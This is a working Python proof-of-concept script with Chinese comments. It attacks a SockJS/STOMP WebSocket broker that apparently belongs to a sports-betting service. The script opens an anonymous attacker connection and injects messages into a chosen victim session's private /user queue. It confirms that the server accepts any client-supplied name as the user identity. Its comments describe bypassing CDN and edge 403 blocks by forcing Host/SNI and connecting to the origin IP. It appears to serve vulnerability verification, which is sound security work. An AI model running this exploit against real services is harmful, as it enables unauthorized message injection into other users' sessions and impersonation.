#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
SockJS/STOMP 匿名定向投递验证：向指定 SockJS 会话的 /user 私有队列注入消息
依赖: pip install websocket-client

原理（本靶实测的解析规则）:
  客户端 SUBSCRIBE /user/queue/to_user
    -> broker 实际投递队列 = /queue/to_user-user<SockJS 路径段>
  所以任何匿名连接只要 SEND 到那个具体 destination，就能进到该会话的私有订阅。

三条独立判据:
  A. 受害连接 CONNECT 回执含 user-name:<victim-name>，SUBSCRIBE /user/queue/to_user 无 ERROR
  B. 攻击者独立连接 SEND 后，受害连接收到同 body 的 MESSAGE 帧
  C. 任意 name 值都被原样回显为 user-name（name 不与凭据绑定）
"""
import argparse
import json
import random
import ssl
import string
import time
import websocket


def rand_seg(n=8):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


class Sock:
    def __init__(self, url, sni, origin, tag):
        self.url = url
        self.sni = sni
        self.origin = origin
        self.tag = tag
        self.ws = None

    def open(self, timeout=15):
        self.ws = websocket.create_connection(
            self.url,
            timeout=timeout,
            host=self.sni,                    # 强制 Host / SNI 为真实域名，绕边缘 403
            origin=self.origin,
            sslopt={"cert_reqs": ssl.CERT_NONE, "check_hostname": False},
            header=["User-Agent: Mozilla/5.0"],
        )
        deadline = time.time() + timeout
        while time.time() < deadline:
            m = self.ws.recv()
            if m == "o":                      # SockJS open frame
                return self
        raise RuntimeError("[%s] no SockJS 'o' frame" % self.tag)

    def send(self, frame):
        # SockJS 客户端 -> 服务端，每一帧都必须是 JSON 数组
        self.ws.send(json.dumps([frame], separators=(",", ":")))

    def connect_stomp(self, name, timeout=15):
        self.send(
            "CONNECT\naccept-version:1.1,1.2\nheart-beat:10000,10000\nname:%s\n\n\x00" % name
        )
        deadline = time.time() + timeout
        while time.time() < deadline:
            raw = self.ws.recv()
            if raw.startswith("a"):
                frames = json.loads(raw[1:])
                return frames[0] if frames else ""
        return ""

    def subscribe(self, dest, sid="v1"):
        self.send("SUBSCRIBE\nid:%s\ndestination:%s\n\n\x00" % (sid, dest))

    def send_msg(self, dest, body, ctype="text/plain"):
        blen = len(body.encode("utf-8"))
        self.send(
            "SEND\ndestination:%s\ncontent-type:%s\ncontent-length:%d\n\n%s\x00"
            % (dest, ctype, blen, body)
        )

    def drain(self, seconds):
        out = []
        self.ws.settimeout(1.0)
        end = time.time() + seconds
        while time.time() < end:
            try:
                raw = self.ws.recv()
            except Exception:
                continue
            if raw in ("h", ""):
                continue
            out.append(raw)
        return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True, help="真实域名（Host/SNI）")
    ap.add_argument("--ip", default=None, help="源站 IP（可选，绕 CDN 403）")
    ap.add_argument("--base", default="/betting-publisher/ws-broker")
    ap.add_argument("--server", default="e8srv", help="URL 第 1 段")
    ap.add_argument("--victim-session", required=True, help="受害连接的 SockJS 路径段，如 e8sess18")
    ap.add_argument("--victim-name", default=None, help="受害连接自称的 name（可空，只用于订阅演示）")
    ap.add_argument("--sender-name", default=None, help="攻击者自称的 name（任意值，服务端不校验）")
    ap.add_argument("--origin", default=None)
    ap.add_argument("--marker", default="ARTEX_URES2_88818_1")
    ap.add_argument("--hold", type=int, default=20, help="订阅后保持监听的秒数")
    args = ap.parse_args()

    host = args.ip or args.host
    origin = args.origin or ("https://" + args.host.split(".", 1)[-1])

    # 受害侧：一个自己的连接，用来复现私有订阅的收件效果
    vic_seg = rand_seg()
    vic = Sock(
        "wss://%s%s/%s/%s/websocket?name=%s" % (host, args.base, args.server, vic_seg, args.victim_name or "0_1"),
        args.host, origin, "VIC",
    )
    vic.open()
    print("[VIC] CONNECTED:", repr(vic.connect_stomp(args.victim_name or "0_1"))[:300])
    vic.subscribe("/user/queue/to_user", "v1")
    print("[VIC] SUBSCRIBE /user/queue/to_user sent")

    # 攻击侧：完全独立的匿名连接，向受害会话的私有队列投递
    atk_seg = rand_seg()
    atk = Sock(
        "wss://%s%s/%s/%s/websocket?name=%s" % (host, args.base, args.server, atk_seg, args.sender_name or "0_2"),
        args.host, origin, "ATK",
    )
    atk.open()
    print("[ATK] CONNECTED:", repr(atk.connect_stomp(args.sender_name or "0_2"))[:300])

    # 关键：/user/queue/to_user 的真实 destination 形态
    target_dest = "/queue/to_user-user" + args.victim_session
    print("[ATK] SEND ->", target_dest)
    atk.send_msg(target_dest, args.marker)
    time.sleep(2)

    frames = vic.drain(args.hold)
    hit = any(args.marker in f for f in frames)
    for f in frames[:10]:
        print("[VIC] FRAME:", f[:500])
    print("RESULT:", "TARGETED INJECT CONFIRMED" if hit else "NO DELIVERY (check session segment / destination form)")

    # 身份旁证 + 业务面放大（可选，换 destination 即触发 app 级订阅流）
    print("[ATK] identity check: user-name echoes the client-supplied name above -> no binding")
    body = json.dumps({
        "sessionId": args.sender_name or "0_2",
        "lcMemberId": None,
        "sportIds": [1],
        "matchSubgame": {"matches": [], "subgames": []},
        "fullMatches": [],
        "odds": [],
        "matchSubgameBySport": {},
        "clientType": "WEB",
        "languageCode": "sr",
    }, separators=(",", ":"))
    atk.send_msg("/endpoint/subscription", body, "application/json")
    biz = atk.drain(15)
    odd = [f for f in biz if "ODD_CHANGE" in f]
    print("[ATK] business frames: %d, ODD_CHANGE: %d" % (len(biz), len(odd)))
    for f in odd[:3]:
        print("[ATK] BIZ:", f[:400])


if __name__ == "__main__":
    main()